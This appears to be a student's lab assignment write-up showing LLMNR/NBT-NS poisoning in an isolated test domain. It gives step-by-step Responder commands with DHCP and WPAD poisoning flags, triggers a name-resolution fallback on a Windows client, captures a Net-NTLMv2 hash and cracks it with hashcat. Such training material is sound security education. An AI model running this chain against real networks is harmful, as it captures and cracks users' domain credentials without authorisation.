# LLMNR Poisoning with Responder (Assignment 2)

**Lab Setup (Host-Only | Domain: `name.com` | Win 10 Firewall OFF)**
- **DC (Windows Server 2016):** `192.168.10.1`
- **Client (Windows 10):** `192.168.10.2`
- **Attacker (Kali Linux):** `192.168.10.3`

**Exam Key Points:** Exploits Windows' default **DNS fallback** (**LLMNR / NBT-NS**). Chain: DNS fails > Local broadcast > **Responder** spoofs target > Victim sends **Net-NTLMv2** hash > Cracked offline with **Hashcat (`-m 5600`)**.
- **Flags (`-I eth0 -dwv`):** `-I eth0` (interface) | `-d` (DHCP poisoning) | `-w` (WPAD rogue proxy) | `-v` (verbose)

## 1. Lab Prep & Connectivity
Deploy DC (`name.com`) & create domain user > Join Win 10 to domain (same subnet) > Add Kali to same network > Turn **OFF** Win 10 Firewall > Verify all VMs `ping` each other

## 2. Install & Run Responder (Kali)
`sudo apt update && sudo apt install responder -y` > `sudo responder -I eth0 -dwv`

## 3. Trigger DNS Fallback (Windows 10)
`Win + R` > Enter non-existent share path (e.g., `\\Folder-\-file`) > Enter

## 4. Save Hash & Wordlist (Kali)
Copy captured **NTLMv2** hash (`Client_name::CLIENT...`) from Responder > `nano hash.txt` > Paste > Save (`Ctrl + X` > `Y` > `Enter`) > `nano wordlist.txt` > Add random passwords + actual user password > Save

## 5. Crack Hash with Hashcat (Kali)
`hashcat -m 5600 hash.txt wordlist.txt` > Display recovered password: `hashcat -m 5600 hash.txt --show`
